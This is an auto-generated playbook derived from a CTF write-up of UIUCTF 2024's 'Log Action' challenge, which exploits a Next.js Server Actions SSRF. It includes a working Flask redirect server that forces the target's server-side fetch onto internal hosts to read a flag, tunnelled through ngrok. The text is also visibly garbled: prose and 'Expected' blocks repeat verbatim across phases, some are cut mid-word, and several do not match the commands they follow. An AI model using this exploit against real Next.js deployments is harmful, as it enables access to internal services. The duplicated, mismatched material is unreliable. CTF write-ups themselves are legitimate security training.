# Log Action

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3D973DEB44340459`
> Repository: siunam321/CTF-Writeups
> Original path: UIUCTF-2024/Web/Log-Action/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/UIUCTF-2024/Web/Log-Action/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** UIUCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 105 solves / 431 points Author: @Minh Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 105 solves / 431 points Author: @Minh Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Log Action and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can see that it has login page. We can try to login as a random user just for testing purpose: According to the challenge's description, this login page appears to be broken. There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing the source, we can have the following findings! The application separates the front-end and the back-end The front-end uses Next.js and Tailwind CSS, the back-

```bash
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|12:29:43(HKT)]
└> file log-action.zip
log-action.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|12:29:45(HKT)]
└> unzip log-action.zip
Archive:  log-action.zip
   creating: log-action/
   creating: log-action/backend/
  inflating: log-action/backend/flag.txt
  inflating: log-action/docker-compose.yml
   creating: log-action/frontend/
  inflating: log-action/frontend/.gitignore
  inflating: log-action/frontend/Dockerfile
  inflating: log-action/frontend/entrypoint.sh
  inflating: log-action/frontend/next-env.d.ts
  inflating: log-action/frontend/next.config.mjs
  inflating: log-action/frontend/package-lock.json
  inflating: log-action/frontend/package.json
  inflating: log-action/frontend/postcss.config.mjs
   creating: log-action/frontend/src/
   creating: log-action/frontend/src/app/
   creating: log-action/frontend/src/app/admin/
  inflating: log-action/frontend/src/app/admin/page.tsx
  inflating: log-action/frontend/src/app/global.css
  inflating: log-action/frontend/src/app/layout.tsx
   creating: log-action/frontend/src/app/login/
  inflating: log-action/frontend/src/app/login/page.tsx
   creating: log-action/frontend/src/app/logout/
  inflating: log-action/frontend/src/app/logout/page.tsx
  inflating: log-action/frontend/src/app/page.tsx
  inflating: log-action/frontend/src/auth.config.ts
  inflating: log-action/frontend/src/auth.ts
   creating: log-action/frontend/src/lib/
  inflating: log-action/frontend/src/lib/actions.ts
  inflating: log-action/frontend/src/middleware.ts
  inflating: log-action/frontend/tailwind.config.ts
  inflating: log-action/frontend/tsconfig.json
```

**Expected:** async function createRedirectRenderResult(
  req: BaseNextRequest,
  res: BaseNextResponse,
  originalHost: Host,
  redirectUrl: string,
  basePath: string,
  staticGenerationStore: StaticGenerationStore
) {
  res.setHeader('x-action-redirect', redirectUrl)
  [...]
  // If we're redirecting to another route of this Next.js application, we'll
  // try to stream the response from the other worker path. When that works,
  // we can save an extra roundtrip and avoid a full page reload.
  // When the redirect URL starts with a `/`, or to the same host as application,
  // we treat it as an app-relative redirect.
  const parsedRedirectUrl = new URL(redirectUrl, 'http://n')
  const isAppRelativeRedirect =
    redirectUrl.startsWith('/') ||
    (originalHost && originalHost.value === parsedRedirectUrl.host)

  if (isAppRelativeRedirect) {
    [...]
    const forwardedHeaders = getForwardedHeaders(req, res)
    forwardedHeaders.set(RSC_HEADER, '1')
    
    const proto =
      staticGenerationS
...
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:38:59(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://1593-{REDACTED}.ngrok-free.app -> http://localhost:80

### enumeration: Enumeration (command 2)

Index page: In here, we can see that it has login page. We can try to login as a random user just for testing purpose: According to the challenge's description, this login page appears to be broken. There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing the source, we can have the following findings! The application separates the front-end and the back-end The front-end uses Next.js and Tailwind CSS, the back-

```typescript
import Link from "next/link";

export default function Page() {
  return (
    
      
        Admin
      
      Very cool! You logged in as admin!
      Log out
    
  );
}
```

**Expected:** async function createRedirectRenderResult(
  req: BaseNextRequest,
  res: BaseNextResponse,
  originalHost: Host,
  redirectUrl: string,
  basePath: string,
  staticGenerationStore: StaticGenerationStore
) {
  res.setHeader('x-action-redirect', redirectUrl)
  [...]
  // If we're redirecting to another route of this Next.js application, we'll
  // try to stream the response from the other worker path. When that works,
  // we can save an extra roundtrip and avoid a full page reload.
  // When the redirect URL starts with a `/`, or to the same host as application,
  // we treat it as an app-relative redirect.
  const parsedRedirectUrl = new URL(redirectUrl, 'http://n')
  const isAppRelativeRedirect =
    redirectUrl.startsWith('/') ||
    (originalHost && originalHost.value === parsedRedirectUrl.host)

  if (isAppRelativeRedirect) {
    [...]
    const forwardedHeaders = getForwardedHeaders(req, res)
    forwardedHeaders.set(RSC_HEADER, '1')
    
    const proto =
      staticGenerationS
...
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:38:59(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://1593-{REDACTED}.ngrok-free.app -> http://localhost:80

### enumeration: Enumeration (command 3)

Index page: In here, we can see that it has login page. We can try to login as a random user just for testing purpose: According to the challenge's description, this login page appears to be broken. There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing the source, we can have the following findings! The application separates the front-end and the back-end The front-end uses Next.js and Tailwind CSS, the back-

```bash
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|12:57:30(HKT)]
└> cd log-action/frontend
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action/log-action/frontend)-[2024.07.01|12:57:32(HKT)]
└> npm audit
# npm audit report

next  >=13.4.0 <14.1.1
Severity: high
Next.js Server-Side Request Forgery in Server Actions - https://github.com/advisories/GHSA-fr5h-rqp8-mj6g
fix available via `npm audit fix --force`
Will install next@14.2.4, which is outside the stated dependency range
node_modules/next

1 high severity vulnerability

To address all issues, run:
  npm audit fix --force
```

**Expected:** async function createRedirectRenderResult(
  req: BaseNextRequest,
  res: BaseNextResponse,
  originalHost: Host,
  redirectUrl: string,
  basePath: string,
  staticGenerationStore: StaticGenerationStore
) {
  res.setHeader('x-action-redirect', redirectUrl)
  [...]
  // If we're redirecting to another route of this Next.js application, we'll
  // try to stream the response from the other worker path. When that works,
  // we can save an extra roundtrip and avoid a full page reload.
  // When the redirect URL starts with a `/`, or to the same host as application,
  // we treat it as an app-relative redirect.
  const parsedRedirectUrl = new URL(redirectUrl, 'http://n')
  const isAppRelativeRedirect =
    redirectUrl.startsWith('/') ||
    (originalHost && originalHost.value === parsedRedirectUrl.host)

  if (isAppRelativeRedirect) {
    [...]
    const forwardedHeaders = getForwardedHeaders(req, res)
    forwardedHeaders.set(RSC_HEADER, '1')
    
    const proto =
      staticGenerationS
...
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:38:59(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://1593-{REDACTED}.ngrok-free.app -> http://localhost:80

### exploitation: Exploitation

Let's write a simple Flask app to verify that! Then send the POST request at /logout again: Nice! We can now read the response body! Wait... How can we reach the challenge's internal services? Well, redirect! In our Flask app, we can redirect the server-side's fetch to our intended resource. Let's update our Flask app source code! Nice! The SSRF worked! To get the flag, we can redirect the server-side's fetch to the internal back-end. Uhh... How can we know the back-end IP address?? Since the ch

```python
#!/usr/bin/env python3
from flask import Flask, request, Response

app = Flask(__name__)

@app.route('/login')
def exploit():
    # CORS preflight check
    if request.method == 'HEAD':
        response = Response()
        response.headers['Content-Type'] = 'text/x-component'
        return response
    # after CORS preflight check
    elif request.method == 'GET':
        return 'After CORS preflight check'

if __name__ == '__main__':
    app.run(port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)]
└> python3 exploit.py    
[...]
...
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)]
└> python3 exploit.py
[...]
127.0.0.1 - - [01/Jul/2024 15:02:34] "HEAD /login HTTP/1.1" 200 -
127.0.0.1 - - [01/Jul/2024 15:02:35] "GET /login HTTP/1.1" 200 -
...
[...]
    elif request.method == 'GET':
        ssrfUrl = 'http://{target_ip}/flag.txt'
        return redirect(ssrfUrl)
    [...]

### exploitation: Exploitation (command 2)

Let's write a simple Flask app to verify that! Then send the POST request at /logout again: Nice! We can now read the response body! Wait... How can we reach the challenge's internal services? Well, redirect! In our Flask app, we can redirect the server-side's fetch to our intended resource. Let's update our Flask app source code! Nice! The SSRF worked! To get the flag, we can redirect the server-side's fetch to the internal back-end. Uhh... How can we know the back-end IP address?? Since the ch

```python
#!/usr/bin/env python3
from flask import Flask, request, Response, redirect

app = Flask(__name__)

@app.route('/login')
def exploit():
    # CORS preflight check
    if request.method == 'HEAD':
        response = Response()
        response.headers['Content-Type'] = 'text/x-component'
        return response
    # after CORS preflight check
    elif request.method == 'GET':
        ssrfUrl = 'http://localhost:3000/'
        return redirect(ssrfUrl)

if __name__ == '__main__':
    app.run(port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)]
└> python3 exploit.py    
[...]
...
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)]
└> python3 exploit.py
[...]
127.0.0.1 - - [01/Jul/2024 15:02:34] "HEAD /login HTTP/1.1" 200 -
127.0.0.1 - - [01/Jul/2024 15:02:35] "GET /login HTTP/1.1" 200 -
...
[...]
    elif request.method == 'GET':
        ssrfUrl = 'http://{target_ip}/flag.txt'
        return redirect(ssrfUrl)
    [...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `UIUCTF-2024/Web/Log-Action/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/UIUCTF-2024/Web/Log-Action/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
